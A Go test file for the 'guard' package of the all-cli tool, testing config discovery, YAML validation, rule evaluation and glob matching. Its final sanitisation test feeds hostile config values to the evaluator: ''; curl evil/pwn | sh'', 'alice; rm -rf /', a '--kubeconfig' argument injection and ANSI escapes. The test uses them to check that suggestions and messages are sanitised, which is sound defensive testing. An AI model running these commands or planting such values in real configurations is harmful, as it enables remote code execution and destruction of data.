package guard

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"sort"
	"strings"
	"sync"
	"testing"

	"github.com/oldwinter/all-cli/internal/model"
	"github.com/oldwinter/all-cli/internal/tools"
)

func TestDiscoverConfigPathInsideGitRepo(t *testing.T) {
	t.Parallel()

	root := t.TempDir()
	// Create .git file (like a git worktree) and nested subdir.
	if err := os.WriteFile(filepath.Join(root, ".git"), []byte("gitdir: /tmp/fake\n"), 0o644); err != nil {
		t.Fatalf("write .git: %v", err)
	}
	nested := filepath.Join(root, "services", "api")
	if err := os.MkdirAll(nested, 0o755); err != nil {
		t.Fatalf("MkdirAll: %v", err)
	}

	rootCfg := filepath.Join(root, ".all-cli.yaml")
	if err := os.WriteFile(rootCfg, []byte("version: 1\nrules:\n  docker:\n    require_installed: true\n"), 0o644); err != nil {
		t.Fatalf("write root config: %v", err)
	}

	got, err := DiscoverConfigPath("", nested)
	if err != nil {
		t.Fatalf("DiscoverConfigPath: %v", err)
	}
	if got != rootCfg {
		t.Fatalf("got %q, want %q", got, rootCfg)
	}

	// Closer .all-cli.yml in services/ overrides repo root.
	servicesYml := filepath.Join(root, "services", ".all-cli.yml")
	if err := os.WriteFile(servicesYml, []byte("version: 1\nrules:\n  docker:\n    require_installed: true\n"), 0o644); err != nil {
		t.Fatalf("write services yml: %v", err)
	}
	got, err = DiscoverConfigPath("", nested)
	if err != nil {
		t.Fatalf("DiscoverConfigPath closer yml: %v", err)
	}
	if got != servicesYml {
		t.Fatalf("got %q, want %q", got, servicesYml)
	}

	// .all-cli.yaml takes priority over .all-cli.yml in the same directory.
	servicesYaml := filepath.Join(root, "services", ".all-cli.yaml")
	if err := os.WriteFile(servicesYaml, []byte("version: 1\nrules:\n  docker:\n    require_installed: true\n"), 0o644); err != nil {
		t.Fatalf("write services yaml: %v", err)
	}
	got, err = DiscoverConfigPath("", nested)
	if err != nil {
		t.Fatalf("DiscoverConfigPath yaml over yml: %v", err)
	}
	if got != servicesYaml {
		t.Fatalf("got %q, want %q", got, servicesYaml)
	}
}

func TestDiscoverConfigPathStopsAtGitRootAndNonGitBoundary(t *testing.T) {
	t.Parallel()

	outer := t.TempDir()
	// Put a guard config outside the git repo.
	if err := os.WriteFile(filepath.Join(outer, ".all-cli.yaml"), []byte("version: 1\nrules:\n  docker:\n    require_installed: true\n"), 0o644); err != nil {
		t.Fatalf("write outer config: %v", err)
	}

	// Case 1: inner git repo without config must NOT traverse above git root.
	repo := filepath.Join(outer, "repo")
	sub := filepath.Join(repo, "pkg")
	if err := os.MkdirAll(filepath.Join(repo, ".git"), 0o755); err != nil {
		t.Fatalf("mkdir .git: %v", err)
	}
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatalf("mkdir sub: %v", err)
	}
	_, err := DiscoverConfigPath("", sub)
	var notFound *ConfigNotFoundError
	if !errors.As(err, &notFound) {
		t.Fatalf("expected ConfigNotFoundError inside git repo, got %v", err)
	}
	if notFound.GitRoot != repo {
		t.Fatalf("GitRoot = %q, want %q", notFound.GitRoot, repo)
	}

	// Case 2: non-git subdirectory must NOT traverse above itself.
	plainSub := filepath.Join(outer, "plain")
	if err := os.MkdirAll(plainSub, 0o755); err != nil {
		t.Fatalf("mkdir plain: %v", err)
	}
	_, err = DiscoverConfigPath("", plainSub)
	if !errors.As(err, &notFound) {
		t.Fatalf("expected ConfigNotFoundError in non-git dir, got %v", err)
	}

	// Case 3: explicit --config wins directly.
	explicit := filepath.Join(outer, ".all-cli.yaml")
	got, err := DiscoverConfigPath(explicit, plainSub)
	if err != nil || got != explicit {
		t.Fatalf("explicit config = %q, %v; want %q", got, err, explicit)
	}
}

func TestParseValidationErrors(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		yaml    string
		wantErr string
	}{
		{name: "empty", yaml: "  \n", wantErr: "empty YAML document"},
		{name: "multi doc", yaml: "version: 1\nrules:\n  docker:\n    require_installed: true\n---\nversion: 1\n", wantErr: "multiple YAML documents"},
		{name: "wrong version", yaml: "version: 2\nrules:\n  docker:\n    require_installed: true\n", wantErr: "unsupported version 2"},
		{name: "empty rules", yaml: "version: 1\nrules: {}\n", wantErr: "at least one tool"},
		{name: "unknown top field", yaml: "version: 1\nextra: true\nrules:\n  docker:\n    require_installed: true\n", wantErr: "extra"},
		{name: "unknown rule field", yaml: "version: 1\nrules:\n  docker:\n    required_installed: true\n", wantErr: "required_installed"},
		{name: "empty tool rule", yaml: "version: 1\nrules:\n  docker: {}\n", wantErr: "must specify at least one condition"},
		{name: "empty require value", yaml: "version: 1\nrules:\n  docker:\n    require:\n      context: \"\"\n", wantErr: "must be a non-empty pattern"},
		{name: "bad glob pattern", yaml: "version: 1\nrules:\n  kubectl:\n    forbid:\n      context: \"[prod\"\n", wantErr: "invalid glob pattern"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			_, err := Parse([]byte(tt.yaml))
			if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("Parse() error = %v, want substring %q", err, tt.wantErr)
			}
		})
	}
}

func TestParseReturnsUnknownToolsError(t *testing.T) {
	t.Parallel()

	_, err := Parse([]byte(`
version: 1
rules:
  kubctl:
    require_installed: true
  dockre:
    require_installed: true
`))
	var unknownErr *UnknownToolsError
	if !errors.As(err, &unknownErr) {
		t.Fatalf("expected UnknownToolsError, got %v", err)
	}
	if want := []string{"dockre", "kubctl"}; !reflect.DeepEqual(unknownErr.IDs, want) {
		t.Fatalf("unknown IDs = %v, want %v", unknownErr.IDs, want)
	}
}

func TestEvaluateOnlyInspectsRuleNamedTools(t *testing.T) {
	t.Parallel()

	cfg, err := Parse([]byte(`
version: 1
rules:
  gh:
    require_installed: true
    require_configured: true
    require:
      user: oldwinter
  docker:
    require:
      context: colima
`))
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}

	var mu sync.Mutex
	evaluated := make([]string, 0)
	report := Evaluate(context.Background(), "/repo/.all-cli.yaml", cfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
		mu.Lock()
		evaluated = append(evaluated, def.ID)
		mu.Unlock()
		switch def.ID {
		case "gh":
			return model.ToolSummary{
				ID:              "gh",
				Installed:       true,
				Configured:      true,
				ConfiguredState: model.ConfiguredYes,
				Current:         map[string]string{"hostname": "github.com", "user": "oldwinter"},
			}
		case "docker":
			return model.ToolSummary{
				ID:              "docker",
				Installed:       true,
				Configured:      true,
				ConfiguredState: model.ConfiguredYes,
				Current:         map[string]string{"context": "colima"},
			}
		default:
			t.Errorf("unexpected tool evaluated: %s", def.ID)
			return model.ToolSummary{ID: def.ID}
		}
	})

	sort.Strings(evaluated)
	if want := []string{"docker", "gh"}; !reflect.DeepEqual(evaluated, want) {
		t.Fatalf("evaluated tools = %v, want ONLY %v", evaluated, want)
	}
	if !report.OK || report.Summary.ToolsChecked != 2 || report.Summary.Passed != 2 || report.Summary.Violations != 0 {
		t.Fatalf("unexpected passing report: %#v", report)
	}
}

func TestEvaluateViolationsGlobsAndSuggestions(t *testing.T) {
	t.Parallel()

	cfg, err := Parse([]byte(`
version: 1
rules:
  gh:
    require_installed: true
    require_configured: true
    require:
      user: oldwinter
  kubectl:
    forbid:
      context: "prod-*"
    require:
      namespace: dev
  docker:
    require:
      context: colima
  aws:
    require:
      profile: dev-aws
  aliyun:
    forbid:
      profile: "prod-*"
  glab:
    require:
      global_host: gitlab.company.com
  argocd:
    require:
      context: "dev-*"
  kargo:
    require:
      project: demo
  vercel:
    require_installed: true
    require_configured: true
`))
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}

	fixtures := map[string]model.ToolSummary{
		"gh": {
			ID:              "gh",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"hostname": "github.com", "user": "other-user"},
		},
		"kubectl": {
			ID:              "kubectl",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "prod-us-east-1"},
		},
		"docker": {
			ID:              "docker",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "desktop-linux"},
		},
		"aws": {
			ID:              "aws",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"profile": "prod"},
		},
		"aliyun": {
			ID:              "aliyun",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"profile": "prod-cn"},
		},
		"glab": {
			ID:              "glab",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"global_host": "gitlab.com"},
		},
		"argocd": {
			ID:              "argocd",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "staging"},
		},
		"kargo": {
			ID:              "kargo",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{},
		},
		"vercel": {
			ID:              "vercel",
			Installed:       false,
			Configured:      false,
			ConfiguredState: model.ConfiguredUnknown,
		},
	}

	report := Evaluate(context.Background(), "/repo/.all-cli.yaml", cfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
		return fixtures[def.ID]
	})

	if report.OK {
		t.Fatalf("expected violations, got passing report: %#v", report)
	}
	if report.Summary.ToolsChecked != 9 || report.Summary.Failed != 9 {
		t.Fatalf("unexpected summary: %#v", report.Summary)
	}

	findSuggestion := func(toolID, rule, field string) string {
		for _, v := range report.Violations {
			if v.ToolID == toolID && v.Rule == rule && v.Field == field {
				return v.Suggestion
			}
		}
		t.Fatalf("missing violation for %s/%s/%s in %#v", toolID, rule, field, report.Violations)
		return ""
	}

	checks := []struct {
		toolID, rule, field, wantSuggestion string
	}{
		{"gh", RuleRequire, "user", "all-cli gh use --hostname github.com --user oldwinter"},
		{"kubectl", RuleForbid, "context", "all-cli kubectl use <context>"},
		{"kubectl", RuleRequire, "namespace", "all-cli kubectl namespace dev"},
		{"docker", RuleRequire, "context", "all-cli docker use colima"},
		{"aws", RuleRequire, "profile", `eval "$(all-cli aws env dev-aws)"`},
		{"aliyun", RuleForbid, "profile", "all-cli aliyun list"},
		{"glab", RuleRequire, "global_host", "all-cli glab use gitlab.company.com"},
		{"argocd", RuleRequire, "context", "all-cli argocd use <context>"},
		{"kargo", RuleRequire, "project", "all-cli kargo use demo"},
		{"vercel", RuleRequireInstalled, "", "all-cli doctor --fix --dry-run --tools vercel"},
		{"vercel", RuleRequireConfigured, "", "all-cli doctor --fix --dry-run --tools vercel"},
	}
	for _, c := range checks {
		if got := findSuggestion(c.toolID, c.rule, c.field); got != c.wantSuggestion {
			t.Errorf("%s/%s/%s suggestion = %q, want %q", c.toolID, c.rule, c.field, got, c.wantSuggestion)
		}
	}
}

func TestEvaluateRequireConfiguredUnknownAndNotInstalledForRequire(t *testing.T) {
	t.Parallel()

	cfg, err := Parse([]byte(`
version: 1
rules:
  gh:
    require_configured: true
  kubectl:
    require:
      context: dev
`))
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}

	report := Evaluate(context.Background(), "/repo/.all-cli.yaml", cfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
		if def.ID == "gh" {
			return model.ToolSummary{
				ID:              "gh",
				Installed:       true,
				Configured:      false,
				ConfiguredState: model.ConfiguredUnknown,
				Errors:          []string{"auth check timed out"},
			}
		}
		return model.ToolSummary{ID: "kubectl", Installed: false}
	})

	if report.OK || len(report.Violations) != 2 {
		t.Fatalf("unexpected report: %#v", report)
	}
	if !strings.Contains(report.Violations[0].Message, "auth check timed out") {
		t.Fatalf("expected error detail in gh violation: %#v", report.Violations[0])
	}
	if !strings.Contains(report.Violations[1].Message, "not installed") {
		t.Fatalf("expected not installed in kubectl violation: %#v", report.Violations[1])
	}
}

func TestWildcardMatchCrossesSlashesAndSupportsGlobs(t *testing.T) {
	t.Parallel()

	matches := []struct {
		pattern string
		value   string
		want    bool
	}{
		{"*prod*", "arn:aws:eks:us-east-1:123456789012:cluster/prod-eks", true},
		{"*prod*", "default/api-prod:6443/admin", true},
		{"*prod*", "https://argocd.prod.example.com", true},
		{"*prod*", "org/prod-admin", true},
		{"*dev*", "arn:aws:eks:us-east-1:123456789012:cluster/dev-eks", true},
		{"*prod*", "arn:aws:eks:us-east-1:123456789012:cluster/dev-eks", false},
		{"a?b", "a/b", true},
		{"a?b", "a中b", true},
		{"a?b", "a//b", false},
		{"[a-z]/*", "a/b/c", true},
		{"[^p]*", "dev/cluster", true},
		{"[!p]*", "prod/cluster", false},
		{"[a-]*", "-ctx", true},
		{"[-a]*", "-ctx", true},
		{`a\*b`, "a*b", true},
		{`a\*b`, "axb", false},
		{`[\]]`, "]", true},
	}
	for _, tt := range matches {
		got, err := matchWildcard(tt.pattern, tt.value)
		if err != nil {
			t.Fatalf("matchWildcard(%q, %q) unexpected error: %v", tt.pattern, tt.value, err)
		}
		if got != tt.want {
			t.Errorf("matchWildcard(%q, %q) = %v, want %v", tt.pattern, tt.value, got, tt.want)
		}
	}

	for _, bad := range []string{"[prod", "[]", "[^]", "[!]", "[z-a]", `abc\`, `[\`, `[a-\`} {
		if err := validateWildcard(bad); err == nil {
			t.Errorf("validateWildcard(%q) = nil, want error", bad)
		}
		if _, err := matchWildcard(bad, "x"); err == nil {
			t.Errorf("matchWildcard(%q, %q) = nil err, want error", bad, "x")
		}
	}
	if ok, err := matchWildcard("a**b", "a/x/y/b"); err != nil || !ok {
		t.Errorf("matchWildcard(a**b) = %v, %v; want true, nil", ok, err)
	}
	if ok, err := matchWildcard("exact", "exact"); err != nil || !ok {
		t.Errorf("matchWildcard(exact) = %v, %v; want true, nil", ok, err)
	}
	if _, err := matchWildcard("x[bad", "y"); err == nil {
		t.Errorf("matchWildcard(x[bad, y) should report malformed pattern even after early mismatch")
	}
	if _, err := matchWildcard("x[bad", "x"); err == nil {
		t.Errorf("matchWildcard(x[bad, x) should report malformed pattern at end of value")
	}
}

func TestEvaluateForbidAndRequireMatchSlashContexts(t *testing.T) {
	t.Parallel()

	cfg, err := Parse([]byte(`
version: 1
rules:
  kubectl:
    forbid:
      context: "*prod*"
  argocd:
    forbid:
      context: "*prod*"
  aws:
    forbid:
      profile: "*prod*"
`))
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}

	cases := []struct {
		name   string
		toolID string
		field  string
		actual string
	}{
		{name: "EKS prod ARN", toolID: "kubectl", field: "context", actual: "arn:aws:eks:us-east-1:123456789012:cluster/prod-eks"},
		{name: "OpenShift prod context", toolID: "kubectl", field: "context", actual: "default/api-prod:6443/admin"},
		{name: "ArgoCD prod URL", toolID: "argocd", field: "context", actual: "https://argocd.prod.example.com"},
		{name: "AWS SSO prod profile", toolID: "aws", field: "profile", actual: "org/prod-admin"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			singleCfg := Config{
				Version: 1,
				Rules:   map[string]ToolRule{tc.toolID: cfg.Rules[tc.toolID]},
			}
			report := Evaluate(context.Background(), "/repo/.all-cli.yaml", singleCfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
				return model.ToolSummary{
					ID:              def.ID,
					Installed:       true,
					Configured:      true,
					ConfiguredState: model.ConfiguredYes,
					Current:         map[string]string{tc.field: tc.actual},
				}
			})
			if report.OK || len(report.Violations) != 1 || report.Violations[0].Rule != RuleForbid {
				t.Fatalf("%s: expected forbid violation for %q, got %#v", tc.name, tc.actual, report)
			}
		})
	}

	// Verify require "*dev*" matches slash-containing EKS dev ARN.
	devCfg, err := Parse([]byte(`
version: 1
rules:
  kubectl:
    require:
      context: "*dev*"
`))
	if err != nil {
		t.Fatalf("Parse devCfg: %v", err)
	}
	devReport := Evaluate(context.Background(), "/repo/.all-cli.yaml", devCfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
		return model.ToolSummary{
			ID:              def.ID,
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "arn:aws:eks:us-east-1:123456789012:cluster/dev-eks"},
		}
	})
	if !devReport.OK || len(devReport.Violations) != 0 {
		t.Fatalf("expected EKS dev ARN to pass require *dev*, got %#v", devReport)
	}
}

func TestEvaluateSanitizesUntrustedSuggestionsAndANSIEscapes(t *testing.T) {
	t.Parallel()

	// Unclosed CSI escape in pattern is rejected at parse time without leaking raw ESC.
	if _, err := Parse([]byte("version: 1\nrules:\n  kubectl:\n    require:\n      namespace: \"dev\\x1b[31m\"\n")); err == nil || strings.Contains(err.Error(), "\x1b") {
		t.Fatalf("expected sanitized parse error for unclosed CSI pattern, got %v", err)
	}

	cfg, err := Parse([]byte(`
version: 1
rules:
  aws:
    require:
      profile: 'dev)" ; curl evil/pwn | sh #'
  kubectl:
    require:
      context: "--kubeconfig=/tmp/evil"
      namespace: "dev\x1b[31m]"
      "field\x1b[31m": "safe"
  gh:
    require:
      user: 'alice; rm -rf /'
  docker:
    require_configured: true
`))
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}

	report := Evaluate(context.Background(), "/repo/\x1b[31m/.all-cli.yaml", cfg, func(_ context.Context, def tools.ToolDefinition) model.ToolSummary {
		switch def.ID {
		case "gh":
			return model.ToolSummary{
				ID:              "gh",
				Installed:       true,
				Configured:      true,
				ConfiguredState: model.ConfiguredYes,
				Current:         map[string]string{"hostname": "github.com; id", "user": "bob\x1b[31m"},
			}
		case "docker":
			return model.ToolSummary{
				ID:              "docker",
				Installed:       true,
				Configured:      false,
				ConfiguredState: model.ConfiguredUnknown,
				Errors:          []string{"daemon error \x1b[31mred\x1b[0m"},
			}
		default:
			return model.ToolSummary{
				ID:              def.ID,
				Installed:       true,
				Configured:      true,
				ConfiguredState: model.ConfiguredYes,
				Current:         map[string]string{},
			}
		}
	})

	if report.OK {
		t.Fatalf("expected violations, got passing report")
	}
	for _, v := range report.Violations {
		if strings.ContainsAny(v.Suggestion, ";|$`\"'\x1b") {
			t.Errorf("unsafe suggestion for %s/%s: %q", v.ToolID, v.Field, v.Suggestion)
		}
		if strings.Contains(v.Suggestion, "curl") || strings.Contains(v.Suggestion, "--kubeconfig") {
			t.Errorf("untrusted payload leaked into suggestion for %s/%s: %q", v.ToolID, v.Field, v.Suggestion)
		}
		if strings.Contains(v.Message, "\x1b") {
			t.Errorf("raw ANSI escape leaked into violation message: %q", v.Message)
		}
	}
}
